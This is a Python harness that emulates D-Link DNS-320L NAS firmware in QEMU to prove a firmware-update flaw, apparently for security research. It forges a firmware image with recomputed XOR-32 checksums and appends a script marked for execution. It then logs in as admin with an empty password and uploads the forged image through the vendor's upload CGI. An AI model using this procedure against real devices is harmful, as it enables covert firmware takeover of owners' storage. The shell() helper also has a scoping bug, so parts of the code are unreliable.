#!/usr/bin/env python3
"""Full-system emulation driver for the D-Link DNS-320L firmware update flaw (B02-02).

Boots the vendor rootfs (armel, BusyBox 1.20.2, lighttpd 1.4.28 + system_mgr.cgi, upload_firmware
v1.02.20130409) unmodified on qemu-system-arm -M virt with a Debian armmp kernel, then

  phase "cli": runs the vendor `upload_firmware` on the console for
               A) the original image, B) an edited image with the original checksum words,
               C) the forged image (edited payload, recomputed XOR-32 words);
  phase "web": logs into the vendor web UI as admin and uploads the forged image exactly the way
               the firmware page does (cmd=cgi_firmware_init_upload, multipart cgi_firmware_upload).

There is no NAND on the emulated board: /sbin/{flash_eraseall,nandwrite,nanddump} are lab
stand-ins that log every call and keep partition contents in /lab/nand/.  The vendor updater,
CGI, lighttpd and boot scripts are not modified.

usage: run_vm.py --base <dir with _work/rootfs, _work/root.sqfs, _work/zip, out/> --poc <poc dir>
                 [--skip-web] [--skip-cli]
Needs: unpacked firmware (see unpack.sh), ~/datasets/kernels/arm_virt, qemu-system-arm, openssl.
"""
import argparse
import datetime
import http.client
import json
import os
import re
import shlex
import signal
import socket
import subprocess
import sys
import threading
import time
import urllib.parse

P = os.path
KERNEL = P.expanduser("~/datasets/kernels/arm_virt")
QEMU = "/usr/bin/qemu-system-arm"
GUEST = "192.168.0.32"
HEADS = ("orig.head", "forged.head", "broken.head", "ext.head", "tail.bin", "ext.tail")
SHIMS = ("flash_eraseall", "nandwrite", "nanddump")


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec="seconds")


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def copy_lab_file(src, dst, mode):
    data = open(src, "rb").read().replace(b"\r\n", b"\n")
    open(dst, "wb").write(data)
    os.chmod(dst, mode)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", required=True)
    ap.add_argument("--poc", required=True)
    ap.add_argument("--skip-web", action="store_true")
    ap.add_argument("--skip-cli", action="store_true")
    a = ap.parse_args()
    base = P.abspath(a.base)
    work, out = P.join(base, "_work"), P.join(base, "out")
    lab = P.join(work, "lab")
    os.makedirs(P.join(lab, "shims"), exist_ok=True)
    os.makedirs(P.join(lab, "fw"), exist_ok=True)
    emu = P.dirname(P.abspath(__file__))
    for f in ("start", "guest_cli.sh", "guest_web.sh", "nand_on.sh"):
        copy_lab_file(P.join(emu, f), P.join(lab, f), 0o755)
    for f in SHIMS:
        copy_lab_file(P.join(emu, "shims", f), P.join(lab, "shims", f), 0o755)

    # ---- test images: the vendor image, a forged one and a negative control --------
    inner = [P.join(work, "zip", f) for f in os.listdir(P.join(work, "zip")) if f.startswith("DLINK")][0]
    fw, labfw = P.join(work, "fw"), P.join(lab, "fw")
    os.makedirs(fw, exist_ok=True)
    imgs = {}
    for kind, mode in (("orig", None), ("forged", "forge"), ("broken", "break")):
        dst = P.join(fw, kind + ".img")
        if mode is None:
            open(dst, "wb").write(open(inner, "rb").read())
        else:
            r = subprocess.run([sys.executable, P.join(a.poc, "fw_image.py"), mode, inner, dst],
                               capture_output=True, text=True, check=True)
            print(r.stdout)
        imgs[kind] = open(dst, "rb").read()
    for kind in imgs:                                   # only the first 512 bytes differ
        open(P.join(labfw, kind + ".head"), "wb").write(imgs[kind][:512])
    assert imgs["orig"][512:] == imgs["forged"][512:] == imgs["broken"][512:]
    # forged image + extension entry: /tmp/poc.sh (mode 755, execute=1) appended to the image
    r = subprocess.run([sys.executable, P.join(a.poc, "fw_image.py"), "addext", P.join(fw, "forged.img"),
                        P.join(fw, "ext.img"), "/tmp", "poc.sh", "755", "1",
                        P.join(emu, "payload", "poc.sh")], capture_output=True, text=True, check=True)
    print(r.stdout)
    imgs["ext"] = open(P.join(fw, "ext.img"), "rb").read()
    assert imgs["ext"][:512] != imgs["forged"][:512]
    assert imgs["forged"][512:] == imgs["ext"][512:len(imgs["forged"])]
    for kind in imgs:                                   # only small pieces differ
        open(P.join(labfw, kind + ".head"), "wb").write(imgs[kind][:512])
    open(P.join(labfw, "tail.bin"), "wb").write(imgs["orig"][512:])
    open(P.join(labfw, "ext.tail"), "wb").write(imgs["ext"][len(imgs["orig"]):])
    for kind in imgs:
        os.remove(P.join(labfw, kind + ".img")) if P.exists(P.join(labfw, kind + ".img")) else None

    # ---- lab HTTPS certificate (lighttpd refuses to start without a PEM) ---------
    subprocess.run(["openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2",
                    "-subj", "/CN=b02.test", "-keyout", P.join(work, "key.pem"),
                    "-out", P.join(work, "test.pem")], capture_output=True, check=True)
    # lighttpd needs key + certificate in one PEM (vendor name: certificate_https_all.pem)
    open(P.join(lab, "web-test.pem"), "wb").write(open(P.join(work, "key.pem"), "rb").read()
                                                  + open(P.join(work, "test.pem"), "rb").read())

    # ---- initramfs ---------------------------------------------------------------
    cpio = P.join(work, "ramfs.cpio")
    subprocess.run([sys.executable, P.join(emu, "build_initramfs.py"), P.join(work, "rootfs"),
                    P.join(KERNEL, "modules"), P.join(work, "root.sqfs"), lab, cpio]
                   + ["fw/%s=%s" % (k, P.join(labfw, k)) for k in HEADS], check=True)

    # ---- QEMU --------------------------------------------------------------------
    h80 = free_port()
    nic = ("user,id=lab,restrict=on,net=192.168.0.0/24,host=192.168.0.2,dhcpstart=" + GUEST
           + ",hostfwd=tcp:127.0.0.1:%d-%s:80" % (h80, GUEST))
    guestlog = P.join(out, "guest.log")
    open(guestlog, "wb").close()
    cmd = [QEMU, "-M", "virt,highmem=off", "-cpu", "cortex-a15", "-m", "1024M", "-smp", "1",
           "-accel", "tcg,thread=single", "-nodefaults", "-display", "none", "-monitor", "none",
           "-no-reboot", "-serial", "stdio", "-pidfile", P.join(work, "arm.pid"),
           "-kernel", P.join(KERNEL, "vmlinuz-6.1.0-50-armmp"), "-initrd", cpio,
           "-append", "console=ttyAMA0,115200 rdinit=/lab/start rootfstype=ramfs loglevel=4 panic=-1 net.ifnames=0",
           "-netdev", nic, "-device", "virtio-net-device,netdev=lab,mac=52:54:00:02:02:32",
           "-object", "rng-random,filename=/dev/urandom,id=rng0", "-device", "virtio-rng-device,rng=rng0",
           "-device", "virtio-serial-device,id=vserial0", "-chardev", "file,id=diag,path=" + guestlog,
           "-device", "virtserialport,chardev=diag,name=lab.diag"]
    open(P.join(out, "qemu-command.txt"), "w").write(shlex.join(cmd) + "\n")
    rec = {"start": now(), "qemu": shlex.join(cmd), "host_port": h80, "guest_ip": GUEST, "phases": {}}

    console = bytearray()
    lock = threading.Lock()
    clog = open(P.join(out, "console.log"), "wb")

    def reader(pipe):
        while True:
            b = os.read(pipe.fileno(), 65536)
            if not b:
                break
            with lock:
                console.extend(b)
                clog.write(b)
                clog.flush()

    def alive():
        if qemu.poll() is not None:
            raise RuntimeError("qemu exited with %d" % qemu.returncode)

    def con_wait(pattern, timeout):
        t = time.monotonic() + timeout
        while time.monotonic() < t:
            with lock:
                m = re.search(pattern, bytes(console[console_mark:]))
            if m:
                return m
            alive()
            time.sleep(0.5)
        raise TimeoutError("console: %r not seen within %ds" % (pattern, timeout))

    def file_wait(path, pattern, offset, timeout):
        t = time.monotonic() + timeout
        while time.monotonic() < t:
            if P.exists(path) and re.search(pattern, open(path, "rb").read()[offset:]):
                return
            alive()
            time.sleep(1)
        raise TimeoutError("%s: %r not seen within %ds" % (path, pattern, timeout))

    def send(line):
        qemu.stdin.write(("\n" + line + "\n").encode())
        qemu.stdin.flush()

    console_mark = 0

    def shell(cmdline, timeout=60):
        """Run one command line on the console root shell and wait for its completion marker."""
        global console_mark
        time.sleep(1)
        with lock:
            console_mark = len(console)
        send(cmdline + '; echo "LAB $?-DONE"')
        con_wait(rb"LAB (\d+)-DONE\r?\n", timeout)

    def run_script(name, begin, end, timeout):
        """Start a guest script on the console; wait for its END marker on the virtio port."""
        offset = P.getsize(guestlog)
        send("sh /lab/" + name)
        file_wait(guestlog, begin.encode(), offset, 60)
        t0 = time.monotonic()
        file_wait(guestlog, end.encode(), offset, timeout)
        return time.monotonic() - t0

    def hreq(method, path, body=None, headers=None, timeout=30):
        c = http.client.HTTPConnection("127.0.0.1", h80, timeout=timeout)
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        data = r.read()
        c.close()
        return r, data

    def on_sig(*_):
        raise KeyboardInterrupt

    for s in (signal.SIGHUP, signal.SIGTERM, signal.SIGINT):
        signal.signal(s, on_sig)
    qemu = None
    try:
        qemu = subprocess.Popen(cmd, stdin=subprocess.PIPE, stdout=subprocess.PIPE,
                                stderr=subprocess.STDOUT, bufsize=0)
        rec["pid"] = qemu.pid
        threading.Thread(target=reader, args=(qemu.stdout,), daemon=True).start()
        print(now(), "qemu pid", qemu.pid, "http 127.0.0.1:%d -> %s:80" % (h80, GUEST), flush=True)
        con_wait(rb"B02LAB: handing over to vendor /sbin/init", 120)
        print(now(), "vendor /sbin/init started", flush=True)

        # 1) the vendor web server answers (same check as the firmware's own boot_finished path)
        ready = False
        t = time.monotonic() + 420
        while time.monotonic() < t:
            try:
                r, data = hreq("GET", "/", headers={"Host": GUEST, "Connection": "close"}, timeout=8)
                ready = r.status == 200
                rec["boot_get_root"] = {"status": r.status, "server": r.getheader("Server"),
                                        "body_bytes": len(data)}
            except (OSError, http.client.HTTPException):
                ready = False
            if ready:
                break
            alive()
            time.sleep(3)
        if not ready:
            raise RuntimeError("vendor lighttpd did not answer GET / in time")
        print(now(), "vendor lighttpd answered GET /:", rec["boot_get_root"], flush=True)

        # 2) console root shell (inittab entry spawned by the vendor init)
        t = time.monotonic() + 240
        while True:
            if time.monotonic() > t:
                raise TimeoutError("no console shell")
            time.sleep(3)
            with lock:
                console_mark = len(console)
            send('echo "LAB mark-$?-set"')
            try:
                con_wait(rb"LAB mark-0-set\r?\n", 9)
                break
            except TimeoutError:
                pass
        time.sleep(2)
        shell("echo shell-ok", 60)
        print(now(), "console root shell ready", flush=True)

        # Lab NAND: the stand-ins shadow /usr/bin/{flash_eraseall,nandwrite,nanddump} (PATH has
        # /sbin first).  Installed only now, so the vendor boot ran with its own tools.
        shell("sh /lab/nand_on.sh", 60)
        if not a.skip_cli:
            t0 = now()
            d = run_script("guest_cli.sh", "=== BEGIN guest_cli ===", "=== END guest_cli ===", 1500)
            rec["phases"]["cli"] = {"start": t0, "seconds": round(d, 1)}
            print(now(), "cli phase done in %.1fs" % d, flush=True)

        if not a.skip_web:
            shell(": > /lab/nand/flash.log; rm -f /lab/nand/mtd1 /lab/nand/mtd2 /lab/nand/mtd3")
            H = {"Host": GUEST, "Connection": "close"}
            F = dict(H, **{"Content-Type": "application/x-www-form-urlencoded"})
            web = {}
            rec["phases"]["web"] = web
            # login exactly as /web/pages/login.html does: cmd=login, username, pwd=Base64(password)
            body = urllib.parse.urlencode({"cmd": "login", "username": "admin", "pwd": "", "port": "80"})
            r, data = hreq("POST", "/cgi-bin/login_mgr.cgi", body, F)
            cookie = (r.getheader("Set-Cookie") or "").split(";")[0]
            web["login"] = {"status": r.status, "location": r.getheader("Location"),
                            "set_cookie": r.getheader("Set-Cookie"), "body": data[:200].decode("latin1")}
            print(now(), "login:", web["login"], flush=True)
            HC = dict(H, Cookie=cookie)
            # the firmware page first asks whether an upload may start ...
            r, data = hreq("POST", "/cgi-bin/system_mgr.cgi", "cmd=cgi_firmware_init_upload", {**F, **HC}, timeout=120)
            web["init_upload"] = {"status": r.status, "body": data[:200].decode("latin1")}
            print(now(), "init_upload:", web["init_upload"], flush=True)
            # ... then submits the multipart form: cmd=cgi_firmware_upload + file=<image>
            bnd = "----B02LabBoundary"
            payload = (("--%s\r\nContent-Disposition: form-data; name=\"cmd\"\r\n\r\ncgi_firmware_upload\r\n"
                        "--%s\r\nContent-Disposition: form-data; name=\"file\"; filename=\"DNS-320L_forged\"\r\n"
                        "Content-Type: application/octet-stream\r\n\r\n" % (bnd, bnd)).encode()
                       + imgs["forged"] + ("\r\n--%s--\r\n" % bnd).encode())
            t0 = time.monotonic()
            r, data = hreq("POST", "/cgi-bin/system_mgr.cgi", payload,
                           dict(HC, **{"Content-Type": "multipart/form-data; boundary=%s" % bnd}), timeout=900)
            web["upload_forged"] = {"status": r.status, "seconds": round(time.monotonic() - t0, 1),
                                    "body": data[:400].decode("latin1")}
            print(now(), "upload:", web["upload_forged"], flush=True)
            d = run_script("guest_web.sh", "=== BEGIN guest_web ===", "=== END guest_web ===", 900)
            web["guest_script_seconds"] = round(d, 1)
            # what the firmware page polls after the upload
            for q in ("cgi_get_firmware_verify", "get_firm_v_xml"):
                r, data = hreq("POST", "/cgi-bin/system_mgr.cgi", "cmd=" + q, {**F, **HC}, timeout=60)
                web[q] = {"status": r.status, "body": data[:400].decode("latin1")}
            print(now(), "web phase done:", web["cgi_get_firmware_verify"], flush=True)
        rec["result"] = "ok"
    except Exception as e:  # keep the evidence, report the failure
        rec["result"] = "error: %s: %s" % (type(e).__name__, e)
        print(now(), rec["result"], flush=True)
    finally:
        if qemu is not None and qemu.poll() is None:
            qemu.terminate()
            try:
                qemu.wait(timeout=10)
            except subprocess.TimeoutExpired:
                qemu.kill()
                qemu.wait()
        time.sleep(1)
        left = subprocess.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout
        rec["remaining_qemu_for_this_run"] = [l for l in left.splitlines()
                                              if qemu is not None and l.split()[0] == str(qemu.pid)]
        rec["end"] = now()
        open(P.join(out, "run.json"), "w").write(json.dumps(rec, indent=2) + "\n")
        clog.close()
        print(json.dumps({k: rec.get(k) for k in ("result", "remaining_qemu_for_this_run", "end")}, indent=1),
              flush=True)
    return 0 if rec.get("result") == "ok" else 1


if __name__ == "__main__":
    sys.exit(main())
